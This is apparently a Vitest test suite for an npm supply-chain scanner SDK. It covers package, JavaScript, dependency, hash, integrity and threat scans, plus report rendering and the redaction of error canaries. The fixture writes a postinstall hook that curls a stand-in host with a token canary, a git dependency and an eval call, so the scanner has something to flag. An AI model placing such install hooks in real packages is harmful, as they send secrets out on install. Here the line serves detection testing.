import { createHash } from 'node:crypto';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { createSentinel } from '../src/sdk/index.js';
import { SentinelError } from '../src/sdk/sdk.errors.js';

describe('public Sentinel SDK', () => {
  const roots: string[] = [];
  afterEach(async () => { await Promise.all(roots.splice(0).map((path) => rm(path, { recursive: true, force: true }))); });

  async function workspace(): Promise<string> {
    const root = await mkdtemp('/private/tmp/npm-sentinel-sdk-test-'); roots.push(root);
    await writeFile(join(root, 'package.json'), JSON.stringify({ name: 'sdk-fixture', version: '1.0.0',
      scripts: { postinstall: 'curl https://example.invalid/x token=SDK_RESULT_CANARY' },
      dependencies: { 'odd-package': 'git+https://example.invalid/repo.git' } }));
    await writeFile(join(root, 'setup.js'), 'eval("inert"); const text = "token=SDK_JS_CANARY";');
    await writeFile(join(root, 'package-lock.json'), JSON.stringify({ name: 'sdk-fixture', version: '1.0.0', lockfileVersion: 3,
      packages: { '': { name: 'sdk-fixture', version: '1.0.0', dependencies: { 'odd-package': 'git+https://example.invalid/repo.git' } },
        'node_modules/odd-package': { name: 'odd-package', version: '1.0.0', resolved: 'https://example.invalid/odd-package.tgz' } } }));
    await writeFile(join(root, 'artifact.tgz'), 'safe synthetic artifact bytes');
    await writeFile(join(root, 'context.json'), JSON.stringify({ packageIdentity: { name: 'sdk-fixture', version: '1.0.0' },
      packageJson: 'package.json', javascriptFiles: [{ path: 'setup.js' }] }));
    return root;
  }

  it('scans all six modes and returns canonical schema 1.2.0 reports', async () => {
    const root = await workspace(); const sdk = createSentinel({ workspaceRoot: root });
    const packageReport = await sdk.scanPackage({ path: 'package.json' });
    const javascriptReport = await sdk.scanJavaScript({ path: 'setup.js', sourceType: 'script' });
    const dependencyReport = await sdk.scanDependencies({ path: 'package.json', lockfilePath: 'package-lock.json' });
    const hashReport = await sdk.hashArtifact({ path: 'artifact.tgz' });
    const bytes = Buffer.from('safe synthetic artifact bytes');
    const match = `sha512-${createHash('sha512').update(bytes).digest('base64')}`;
    const integrityReport = await sdk.verifyIntegrity({ path: 'artifact.tgz', expected: [{ identity: 'fixture', metadata: match }] });
    const threatReport = await sdk.scanThreats({ path: 'context.json' });

    expect(packageReport.analysisMode).toBe('package');
    expect(javascriptReport.analysisMode).toBe('javascript');
    expect(dependencyReport.analysisMode).toBe('dependencies');
    expect(hashReport.analysisMode).toBe('hash');
    expect(integrityReport.analysisMode).toBe('integrity');
    expect(threatReport.analysisMode).toBe('supply-chain-threats');
    for (const report of [packageReport,javascriptReport,dependencyReport,hashReport,integrityReport,threatReport]) {
      expect(report.schemaVersion).toBe('1.2.0'); expect(report.tool.version).toBe('1.2.0'); expect(report.malwareVerdict).toBe('Unknown');
    }
    expect(packageReport.baseFindings.map((item) => item.ruleId)).toContain('NPM-001');
    expect(javascriptReport.baseFindings.map((item) => item.ruleId)).toContain('JS-001');
    expect(dependencyReport.baseFindings.map((item) => item.ruleId)).toContain('DEP-003');
    expect(dependencyReport.riskAssessment.finalScore).toBe(10);
    expect(hashReport.integrity.status).toBe('unverified'); expect(hashReport.baseFindings).toEqual([]);
    expect(integrityReport.integrity.results[0]?.verificationStatus).toBe('match');
    expect(threatReport.analysisAvailability.threatCorrelation).toBe('analyzed');
    expect(dependencyReport.analyzedInputs).toEqual(['package-lock.json','package.json']);
    expect(JSON.stringify(packageReport)).not.toContain('SDK_RESULT_CANARY');
    expect(JSON.stringify(javascriptReport)).not.toContain('SDK_JS_CANARY');
  });

  it('renders four formats, compares reports and exposes immutable capabilities', async () => {
    const sdk = createSentinel({ workspaceRoot: await workspace() });
    const report = await sdk.scanPackage({ path: 'package.json' });
    expect(JSON.parse(await sdk.generateReport({ report, format: 'json' })).analysisMode).toBe('package');
    for (const format of ['html','markdown','sarif'] as const) expect(await sdk.generateReport({ report, format })).toContain('NPM Sentinel');
    const comparison = await sdk.compareReports({ baseline: report, current: report });
    expect(comparison.compatibleScope).toBe(true);
    expect(comparison.findings.every((item) => item.status === 'persistent')).toBe(true);
    expect(sdk.getVersion()).toBe('1.2.0');
    expect(sdk.getCapabilities().analysisModes).toHaveLength(6);
    expect(sdk.getCapabilities().reportFormats).toEqual(['json','html','markdown','sarif']);
    expect(Object.isFrozen(sdk.getCapabilities())).toBe(true);
  });

  it('verifies mismatches without changing integrity semantics', async () => {
    const sdk = createSentinel({ workspaceRoot: await workspace() });
    const wrong = `sha512-${createHash('sha512').update('different').digest('base64')}`;
    const report = await sdk.verifyIntegrity({ path: 'artifact.tgz', expected: [{ identity: 'lockfile-fixture', metadata: wrong }] });
    expect(report.integrity.results[0]?.verificationStatus).toBe('mismatch');
    expect(report.baseFindings.map((item) => item.ruleId)).toContain('INT-001');
    expect(report.riskAssessment.finalScore).toBe(70);
  });

  it('maps public failures to stable codes without exposing paths or causes', async () => {
    const root = await workspace(); const sdk = createSentinel({ workspaceRoot: root });
    try { await sdk.scanPackage({ path: 'missing-secret-token=SDK_ERROR_CANARY.json' }); throw new Error('expected rejection'); }
    catch (error) {
      expect(error).toBeInstanceOf(SentinelError);
      expect((error as SentinelError).code).toBe('IO_ERROR');
      expect(JSON.stringify(error)).not.toContain('SDK_ERROR_CANARY');
      expect((error as Error).stack).toBeDefined();
      expect(JSON.stringify((error as SentinelError).toJSON())).not.toContain(root);
    }
  });
});
